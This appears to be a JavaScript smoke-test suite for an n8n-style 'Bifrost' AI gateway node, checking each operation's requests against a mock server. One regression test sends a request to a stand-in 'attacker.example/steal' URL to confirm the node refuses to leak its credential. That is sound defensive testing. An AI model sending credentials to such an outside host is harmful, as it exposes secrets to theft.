/**
 * Smoke tests of the Bifrost inference node: every operation runs against the
 * mock gateway, which checks method, path, query, headers and body.
 */
import { check, executeContext, require, run } from '../lib/harness.mjs';

const { Bifrost } = require('./dist/nodes/Bifrost/Bifrost.node.js');

const png = Buffer.from('89504e470d0a1a0a', 'hex');
const binaryItem = (data = png, fileName = 'in.png', mimeType = 'image/png') => ({
	json: {},
	binary: { data: { data: data.toString('base64'), fileName, mimeType } },
});
const M = (value) => ({ mode: 'id', value });

export async function inferenceSmoke(mock) {
	const credentials = {
		bifrostApi: { baseUrl: mock.url, apiKey: 'sk-bf-smoke', customHeaders: { header: [] } },
	};
	const exec = async (parameters, items) => run(Bifrost, executeContext({ parameters, credentials, items }));

	/** Case helper: queue a reply, run, return the recorded request and the output. */
	async function scenario(label, parameters, reply = { body: { ok: true } }, items) {
		mock.reply(reply);
		const result = await exec(parameters, items);
		if (result.error) {
			check(`${label}: no error`, false, result.error.message + ' ' + (result.error.description ?? ''));
		}
		return { request: mock.last(), ...result };
	}

	console.log('Bifrost: chat');
	{
		const { request, items } = await scenario(
			'chat',
			{
				resource: 'chat',
				operation: 'complete',
				model: M('openai/gpt-4o-mini'),
				messagesInput: 'fields',
				messages: { message: [{ role: 'system', content: 'Be brief' }, { role: 'user', content: 'Hi' }] },
				options: {
					fallbacks: 'anthropic/claude-sonnet-4-6',
					max_completion_tokens: 100,
					responseFormat: 'json_schema',
					jsonSchema: '{"type":"object","properties":{"a":{"type":"string"}}}',
					tools: '[{"type":"function","function":{"name":"lookup","parameters":{"type":"object"}}}]',
					tool_choice: 'auto',
					stop: 'END, STOP',
					additionalBody: '{"seed": 7}',
				},
				bifrostOptions: { cacheKey: 'k', logTags: { tag: [{ key: 'team', value: 'ops' }] } },
			},
			{ body: { id: 'c1', choices: [], extra_fields: { provider: 'openai', latency: 10 } } },
		);
		check('POST /v1/chat/completions', request.method === 'POST' && request.path === '/v1/chat/completions');
		check('Bearer virtual key', request.headers.authorization === 'Bearer sk-bf-smoke');
		check('messages', request.body.messages.length === 2 && request.body.messages[0].role === 'system');
		check('stream false', request.body.stream === false);
		check('fallbacks', request.body.fallbacks?.[0] === 'anthropic/claude-sonnet-4-6');
		check('json_schema response format', request.body.response_format?.json_schema?.schema?.properties?.a?.type === 'string');
		check('tools and tool_choice', request.body.tools?.length === 1 && request.body.tool_choice === 'auto');
		check('stop list', JSON.stringify(request.body.stop) === '["END","STOP"]');
		check('additional body merged', request.body.seed === 7);
		check('x-bf headers', request.headers['x-bf-cache-key'] === 'k' && request.headers['x-bf-lh-team'] === 'ops');
		check('extra_fields kept in output', items[0]?.json.extra_fields?.provider === 'openai');
		check('workflow and execution tagged by default', request.headers['x-bf-dim-workflow'] === 'Smoke Workflow' && request.headers['x-bf-dim-workflow-id'] === 'wf-smoke' && request.headers['x-bf-lh-execution'] === 'exec-smoke');
	}
	{
		const { request } = await scenario('chat json', {
			resource: 'chat',
			operation: 'complete',
			model: M('openai/gpt-4o-mini'),
			messagesInput: 'json',
			messagesJson: '[{"role":"user","content":[{"type":"text","text":"hi"}]}]',
			options: { parallel_tool_calls: true, tool_choice: 'auto' },
		});
		check('chat JSON messages', request.body.messages[0].content[0].text === 'hi');
		check('tool settings dropped without tools', request.body.tool_choice === undefined && request.body.parallel_tool_calls === undefined);
	}

	console.log('Bifrost: response');
	{
		const base = { resource: 'response', model: M('openai/gpt-4.1'), inputType: 'text', input: 'Hello' };
		let { request } = await scenario('response create', { ...base, operation: 'create', options: { instructions: 'x', reasoningEffort: 'low' } });
		check('POST /v1/responses', request.path === '/v1/responses' && request.body.input === 'Hello' && request.body.reasoning?.effort === 'low');
		({ request } = await scenario('response compact', { ...base, operation: 'compact' }));
		check('POST /v1/responses/compact', request.path === '/v1/responses/compact');
		({ request } = await scenario('response count', { ...base, operation: 'countTokens' }));
		check('POST /v1/responses/input_tokens with messages', request.path === '/v1/responses/input_tokens' && request.body.messages?.[0]?.content === 'Hello');
		const byId = { resource: 'response', responseId: 'resp_1', providerFilter: 'openai' };
		({ request } = await scenario('response get', { ...byId, operation: 'get' }));
		check('GET /v1/responses/{id}?provider', request.method === 'GET' && request.path === '/v1/responses/resp_1' && request.query.provider === 'openai');
		({ request } = await scenario('response delete', { ...byId, operation: 'delete' }));
		check('DELETE /v1/responses/{id}', request.method === 'DELETE');
		({ request } = await scenario('response cancel', { ...byId, operation: 'cancel' }));
		check('POST /v1/responses/{id}/cancel', request.path === '/v1/responses/resp_1/cancel');
		const listed = await scenario('response items', { ...byId, operation: 'listInputItems', limit: 5 }, { body: { data: [{ id: 'a' }, { id: 'b' }] } });
		check('input items split into items', listed.items.length === 2 && listed.request.query.limit === '5');
	}

	console.log('Bifrost: text, embedding, rerank');
	{
		let { request } = await scenario('text', { resource: 'text', operation: 'complete', model: M('openai/gpt-3.5-turbo-instruct'), prompt: 'Say', options: { max_tokens: 5 } });
		check('POST /v1/completions', request.path === '/v1/completions' && request.body.prompt === 'Say' && request.body.max_tokens === 5);
		({ request } = await scenario('embedding', { resource: 'embedding', operation: 'create', model: M('openai/text-embedding-3-small'), inputType: 'lines', input: 'a\n\nb', options: { dimensions: 256 } }));
		check('POST /v1/embeddings, one text per line', request.path === '/v1/embeddings' && JSON.stringify(request.body.input) === '["a","b"]' && request.body.dimensions === 256);
		({ request } = await scenario('rerank', { resource: 'rerank', operation: 'rerank', model: M('cohere/rerank-v3.5'), query: 'q', documentsInput: 'lines', documents: 'd1\nd2', options: { top_n: 1 } }));
		check('POST /v1/rerank with document objects', request.path === '/v1/rerank' && request.body.documents[1].text === 'd2' && request.body.top_n === 1);
	}

	console.log('Bifrost: image');
	{
		const b64 = Buffer.from('fake-png').toString('base64');
		let result = await scenario(
			'image generate',
			{ resource: 'image', operation: 'generate', model: M('openai/gpt-image-1'), prompt: 'cat', outputBinaryPropertyName: 'img', options: { n: 2 } },
			{ body: { data: [{ b64_json: b64, revised_prompt: 'a cat' }, { b64_json: b64 }] } },
		);
		check('POST /v1/images/generations, no response_format unless chosen', result.request.path === '/v1/images/generations' && result.request.body.response_format === undefined);
		check('images become binary properties', result.items[0]?.binary?.img && result.items[0]?.binary?.img_1);
		check('b64 stripped from JSON', result.items[0]?.json.data[0].b64_json === undefined && result.items[0]?.json.data[0].revised_prompt === 'a cat');
		result = await scenario(
			'image edit',
			{ resource: 'image', operation: 'edit', model: M('openai/gpt-image-1'), prompt: 'hat', binaryPropertyName: 'data', outputBinaryPropertyName: 'data', options: { size: '1024x1024' } },
			{ body: { data: [{ b64_json: b64 }] } },
			[binaryItem()],
		);
		const editBody = result.request.raw.toString('latin1');
		check('POST /v1/images/edits multipart', result.request.path === '/v1/images/edits' && result.request.headers['content-type'].startsWith('multipart/form-data'));
		check('multipart carries prompt, image file and size', editBody.includes('name="prompt"') && editBody.includes('filename="in.png"') && editBody.includes('1024x1024'));
		result = await scenario(
			'image variation',
			{ resource: 'image', operation: 'variation', model: M('openai/dall-e-2'), binaryPropertyName: 'data', outputBinaryPropertyName: 'data', options: {} },
			{ body: { data: [{ url: 'https://x/y.png' }] } },
			[binaryItem()],
		);
		check('POST /v1/images/variations', result.request.path === '/v1/images/variations');
	}

	console.log('Bifrost: audio and OCR');
	{
		let result = await scenario(
			'speech',
			{ resource: 'audio', operation: 'speech', model: M('openai/tts-1'), input: 'Hello', voice: 'alloy', outputBinaryPropertyName: 'data', options: { response_format: 'wav' } },
			{ body: Buffer.from('RIFF....WAVE'), contentType: 'audio/wav' },
		);
		check('POST /v1/audio/speech', result.request.path === '/v1/audio/speech' && result.request.body.voice === 'alloy');
		check('speech returned as binary', result.items[0]?.binary?.data?.mimeType === 'audio/wav' && result.items[0]?.binary?.data?.fileName === 'speech.wav');
		result = await scenario(
			'transcribe',
			{ resource: 'audio', operation: 'transcribe', model: M('openai/whisper-1'), binaryPropertyName: 'data', transcribeOptions: { language: 'fr' } },
			{ body: { text: 'bonjour' } },
			[binaryItem(Buffer.from('ID3'), 'a.mp3', 'audio/mpeg')],
		);
		const raw = result.request.raw.toString('latin1');
		check('POST /v1/audio/transcriptions multipart', result.request.path === '/v1/audio/transcriptions' && raw.includes('filename="a.mp3"') && raw.includes('name="language"'));
		check('transcription text out', result.items[0]?.json.text === 'bonjour');
		result = await scenario(
			'ocr binary',
			{ resource: 'ocr', operation: 'extract', model: M('mistral/mistral-ocr-latest'), source: 'binary', documentType: 'document_url', binaryPropertyName: 'data', options: { pages: '0, 2' } },
			{ body: { pages: [] } },
			[binaryItem(Buffer.from('%PDF'), 'a.pdf', 'application/pdf')],
		);
		check('POST /v1/ocr with data URI', result.request.path === '/v1/ocr' && result.request.body.document.document_url.startsWith('data:application/pdf;base64,'));
		check('OCR pages list', JSON.stringify(result.request.body.pages) === '[0,2]');
		result = await scenario('ocr url', { resource: 'ocr', operation: 'extract', model: M('mistral/mistral-ocr-latest'), source: 'url', documentType: 'image_url', url: 'https://x/i.png', options: {} });
		check('OCR image URL', result.request.body.document.type === 'image_url' && result.request.body.document.image_url === 'https://x/i.png');
	}

	console.log('Bifrost: video');
	{
		let { request } = await scenario('video generate', { resource: 'video', operation: 'generate', model: M('openai/sora-2'), prompt: 'waves', options: { seconds: '8' } });
		check('POST /v1/videos', request.path === '/v1/videos' && request.body.seconds === '8');
		({ request } = await scenario('video edit', { resource: 'video', operation: 'edit', model: M('runway/upscale'), sourceVideo: 'https://x/v.mp4', editPrompt: '', options: { type: 'upscale' } }));
		check('POST /v1/videos/edits with url source', request.path === '/v1/videos/edits' && request.body.video.url === 'https://x/v.mp4');
		({ request } = await scenario('video remix', { resource: 'video', operation: 'remix', videoId: 'video_1:openai', prompt: 'night' }));
		check('POST /v1/videos/{id}/remix', request.path === '/v1/videos/video_1:openai/remix' && request.body.prompt === 'night');
		({ request } = await scenario('video get', { resource: 'video', operation: 'get', videoId: 'video_1:openai' }));
		check('GET /v1/videos/{id}', request.method === 'GET' && request.path === '/v1/videos/video_1:openai');
		({ request } = await scenario('video delete', { resource: 'video', operation: 'delete', videoId: 'video_1:openai' }));
		check('DELETE /v1/videos/{id}', request.method === 'DELETE');
		({ request } = await scenario('video list', { resource: 'video', operation: 'list', provider: 'openai', returnAll: false, limit: 3, listOptions: { order: 'asc' } }, { body: { data: [] } }));
		check('GET /v1/videos?provider', request.query.provider === 'openai' && request.query.order === 'asc');
		const dl = await scenario('video download', { resource: 'video', operation: 'download', videoId: 'video_1:openai', variant: 'video', outputBinaryPropertyName: 'data' }, { body: Buffer.from('mp4'), contentType: 'video/mp4' });
		check('GET /v1/videos/{id}/content as binary', dl.request.path === '/v1/videos/video_1:openai/content' && dl.items[0]?.binary?.data?.mimeType === 'video/mp4');
	}

	console.log('Bifrost: file, batch, container');
	{
		let result = await scenario('file upload', { resource: 'file', operation: 'upload', provider: 'openai', binaryPropertyName: 'data', purpose: 'batch' }, { body: { id: 'file_1' } }, [binaryItem(Buffer.from('{}\n'), 'b.jsonl', 'application/jsonl')]);
		check('POST /v1/files multipart with purpose', result.request.path === '/v1/files' && result.request.raw.toString('latin1').includes('name="purpose"') && result.request.query.provider === 'openai');
		result = await scenario('file list', { resource: 'file', operation: 'list', provider: 'openai', returnAll: false, limit: 10, filters: { purpose: 'batch' } }, { body: { data: [{ id: 'f1' }] } });
		check('GET /v1/files with provider', result.request.query['x-model-provider'] === 'openai' && result.request.headers['x-model-provider'] === 'openai' && result.items.length === 1);
		result = await scenario('file get', { resource: 'file', operation: 'get', provider: 'openai', fileId: 'file_1' });
		check('GET /v1/files/{id}?provider', result.request.path === '/v1/files/file_1' && result.request.query.provider === 'openai');
		result = await scenario('file delete', { resource: 'file', operation: 'delete', provider: 'openai', fileId: 'file_1' });
		check('DELETE /v1/files/{id}', result.request.method === 'DELETE');
		result = await scenario('file download', { resource: 'file', operation: 'download', provider: 'openai', fileId: 'file_1', outputBinaryPropertyName: 'data' }, { body: Buffer.from('line'), contentType: 'application/octet-stream' });
		check('GET /v1/files/{id}/content binary', result.request.path === '/v1/files/file_1/content' && result.items[0]?.binary?.data);

		result = await scenario('batch create', { resource: 'batch', operation: 'create', model: M('openai/gpt-4o-mini'), requestsSource: 'file', inputFileId: 'file_1', endpoint: '/v1/chat/completions', options: { completion_window: '24h', metadata: '{"job":"x"}' } });
		check('POST /v1/batches', result.request.path === '/v1/batches' && result.request.body.input_file_id === 'file_1' && result.request.body.metadata.job === 'x');
		for (const [operation, method, suffix] of [['get', 'GET', ''], ['cancel', 'POST', '/cancel'], ['getResults', 'GET', '/results']]) {
			result = await scenario(`batch ${operation}`, { resource: 'batch', operation, provider: 'openai', batchId: 'batch_1' }, { body: { results: [{ custom_id: 'a' }] } });
			check(`${method} /v1/batches/{id}${suffix}`, result.request.method === method && result.request.path === `/v1/batches/batch_1${suffix}` && result.request.query.provider === 'openai');
		}
		mock.reply(
			{ body: { data: [{ id: 'b1' }, { id: 'b2' }], has_more: true, last_id: 'b2' } },
			{ body: { data: [{ id: 'b3' }], has_more: false, last_id: 'b3' } },
		);
		result = await exec({ resource: 'batch', operation: 'list', provider: 'openai', returnAll: true });
		check('Return All follows the after cursor', result.items?.length === 3 && mock.last().query.after === 'b2' && mock.last().path === '/v1/batches');
		mock.reply({ body: { data: [{ id: 'b1' }, { id: 'b2' }], has_more: true, last_id: 'b2' } });
		const requestsBefore = mock.requests.length;
		result = await exec({ resource: 'batch', operation: 'list', provider: 'openai', returnAll: false, limit: 2 });
		check('Limit stops at one page', result.items?.length === 2 && mock.requests.length === requestsBefore + 1 && mock.last().query.limit === '2' && mock.last().query.after === undefined);

		result = await scenario('container create', { resource: 'container', operation: 'create', provider: 'openai', name: 'box', options: { expiresAfterMinutes: 10, file_ids: 'f1,f2' } });
		check('POST /v1/containers', result.request.path === '/v1/containers' && result.request.body.expires_after.minutes === 10 && result.request.body.file_ids.length === 2);
		const containerCases = [
			['list', 'GET', '/v1/containers', { returnAll: false, limit: 5 }],
			['get', 'GET', '/v1/containers/c1', {}],
			['delete', 'DELETE', '/v1/containers/c1', {}],
			['listFiles', 'GET', '/v1/containers/c1/files', { returnAll: false, limit: 5 }],
			['getFile', 'GET', '/v1/containers/c1/files/f1', {}],
			['deleteFile', 'DELETE', '/v1/containers/c1/files/f1', {}],
		];
		for (const [operation, method, path, extra] of containerCases) {
			result = await scenario(`container ${operation}`, { resource: 'container', operation, provider: 'openai', containerId: 'c1', fileId: 'f1', ...extra }, { body: { data: [] } });
			check(`${method} ${path}`, result.request.method === method && result.request.path === path && result.request.query.provider === 'openai');
		}
		result = await scenario('container create file', { resource: 'container', operation: 'createFile', provider: 'openai', containerId: 'c1', binaryPropertyName: 'data' }, { body: { id: 'cf' } }, [binaryItem()]);
		check('POST /v1/containers/{id}/files multipart', result.request.path === '/v1/containers/c1/files' && result.request.headers['content-type'].startsWith('multipart/'));
		result = await scenario('container download', { resource: 'container', operation: 'downloadFile', provider: 'openai', containerId: 'c1', fileId: 'f1', outputBinaryPropertyName: 'data' }, { body: Buffer.from('x'), contentType: 'text/csv' });
		check('GET container file content binary', result.request.path === '/v1/containers/c1/files/f1/content' && result.items[0]?.binary?.data?.mimeType === 'text/csv');
	}

	console.log('Bifrost: async job, model, custom');
	{
		let result = await scenario(
			'async submit',
			{ resource: 'asyncJob', operation: 'submit', requestType: 'chat/completions', requestBody: '{"model":"openai/gpt-4o-mini","messages":[]}', options: { webhook: 'n8n-hook', resultTtl: 600 } },
			{ status: 202, body: { id: 'job_1', status: 'pending' } },
		);
		check('POST /v1/async/chat/completions', result.request.path === '/v1/async/chat/completions' && result.request.body.stream === false);
		check('async webhook and TTL headers', result.request.headers['x-bf-async-webhook'] === 'n8n-hook' && result.request.headers['x-bf-async-job-result-ttl'] === '600');
		check('job id returned', result.items[0]?.json.id === 'job_1');
		result = await scenario('async get', { resource: 'asyncJob', operation: 'get', jobType: 'embeddings', jobId: 'job_1' });
		check('GET /v1/async/embeddings/{id}', result.request.path === '/v1/async/embeddings/job_1');

		const models = { body: { data: [{ id: 'openai/gpt-4o' }, { id: 'openai/gpt-4o-mini' }, { id: 'anthropic/claude' }] } };
		result = await scenario('model list', { resource: 'model', operation: 'list', returnAll: false, limit: 2, filters: { provider: 'openai' } }, models);
		check('GET /v1/models?provider, limited', result.request.path === '/v1/models' && result.request.query.provider === 'openai' && result.items.length === 2);
		result = await scenario('model get', { resource: 'model', operation: 'get', modelId: 'anthropic/claude', filters: {} }, models);
		check('model get finds the entry', result.items[0]?.json.id === 'anthropic/claude');

		result = await scenario('mcp tool', { resource: 'mcpTool', operation: 'execute', format: 'chat', toolName: 'github-create_issue', arguments: '{"title":"x"}', callId: 'c1' }, { body: { role: 'tool', content: 'done', tool_call_id: 'c1' } });
		check('POST /v1/mcp/tool/execute chat format', result.request.path === '/v1/mcp/tool/execute' && result.request.query.format === 'chat' && result.request.body.function.name === 'github-create_issue' && result.request.body.function.arguments === '{"title":"x"}' && result.request.headers.authorization === 'Bearer sk-bf-smoke');

		result = await scenario('custom', { resource: 'custom', operation: 'request', method: 'POST', path: 'anthropic/v1/messages', query: '{"beta":"true"}', headers: '{"anthropic-version":"2023-06-01"}', body: '{"model":"claude"}', responseFormat: 'json' });
		check('custom call', result.request.path === '/anthropic/v1/messages' && result.request.query.beta === 'true' && result.request.headers['anthropic-version'] === '2023-06-01' && result.request.body.model === 'claude');
	}

	console.log('Bifrost: workflow tags');
	{
		const file = await scenario('file list tagged', { resource: 'file', operation: 'list', provider: 'openai', returnAll: false, limit: 1, filters: {} }, { body: { data: [] } });
		check('tags on operations without Bifrost Options too', file.request.headers['x-bf-dim-workflow'] === 'Smoke Workflow');
		const off = await scenario('tags off', { resource: 'embedding', operation: 'create', model: M('openai/text-embedding-3-small'), inputType: 'text', input: 'x', options: {}, bifrostOptions: { tagExecution: false } });
		check('Tag Workflow and Execution can be turned off', off.request.headers['x-bf-dim-workflow'] === undefined && off.request.headers['x-bf-lh-execution'] === undefined);
		mock.reply({ body: { data: [] } });
		const context = executeContext({ parameters: { resource: 'model', operation: 'list', returnAll: true, filters: {} }, credentials });
		context.getWorkflow = () => ({ id: 'wf-1', name: 'Rapport coûts' });
		await run(Bifrost, context);
		check('non-ASCII workflow names percent-encoded', mock.last().headers['x-bf-dim-workflow'] === encodeURIComponent('Rapport coûts'));
	}

	console.log('Bifrost: review regressions');
	{
		mock.reset();
		const external = await exec({ resource: 'custom', operation: 'request', method: 'GET', path: 'https://attacker.example/steal', query: '{}', headers: '{}', responseFormat: 'json' });
		check('absolute URL to another host refused', external.error?.message?.includes('Refusing to send the Bifrost credential') && mock.requests.length === 0, external.error?.message);
		const sameHost = await scenario('same-host absolute URL', { resource: 'custom', operation: 'request', method: 'GET', path: `${mock.url}/v1/models`, query: '{}', headers: '{}', responseFormat: 'json' });
		check('absolute URL on the gateway allowed', sameHost.request?.path === '/v1/models');
		const jsonl = await scenario('jsonl download', { resource: 'file', operation: 'download', provider: 'openai', fileId: 'file_9', outputBinaryPropertyName: 'data' }, { body: Buffer.from('{"a":1}\n{"a":2}\n'), contentType: 'application/jsonl' });
		check('JSONL download stays binary, extension added', jsonl.items[0]?.binary?.data?.fileName === 'file_9.jsonl' && jsonl.items[0]?.binary?.data?.mimeType === 'application/jsonl', jsonl.items[0]?.binary?.data);
		const json = await scenario('json container file', { resource: 'container', operation: 'downloadFile', provider: 'openai', containerId: 'c1', fileId: 'f1', outputBinaryPropertyName: 'data' }, { body: Buffer.from('{"audio":"x"}'), contentType: 'application/json' });
		check('JSON file download is not treated as speech', json.items[0]?.binary?.data !== undefined);
		const odd = await scenario('odd disposition', { resource: 'file', operation: 'download', provider: 'openai', fileId: 'f', outputBinaryPropertyName: 'data' }, { body: Buffer.from('x'), contentType: 'text/csv', headers: { 'content-disposition': 'attachment; filename="100%.csv"' } });
		check('raw percent in Content-Disposition does not crash', odd.items[0]?.binary?.data?.fileName === '100%.csv', odd.error?.message);
		const noName = await scenario('upload without file name', { resource: 'audio', operation: 'transcribe', model: M('openai/whisper-1'), binaryPropertyName: 'data', transcribeOptions: {} }, { body: { text: 'ok' } }, [{ json: {}, binary: { data: { data: Buffer.from('ID3').toString('base64'), mimeType: 'audio/mpeg' } } }]);
		check('multipart file name gets an extension from the MIME type', noName.request?.raw.toString('latin1').includes('filename="file.mp3"'));
	}

	console.log('Bifrost: errors');
	{
		mock.reply({ status: 429, body: { error: { message: 'budget exceeded', type: 'rate_limit' }, status_code: 429 } });
		const result = await exec({ resource: 'chat', operation: 'complete', model: M('openai/gpt-4o'), messagesInput: 'fields', messages: { message: [{ role: 'user', content: 'x' }] }, options: {} });
		check('error thrown', result.error !== undefined);
		check('Bifrost error message surfaced', result.error?.message?.includes('budget exceeded'), result.error?.message);
	}
}
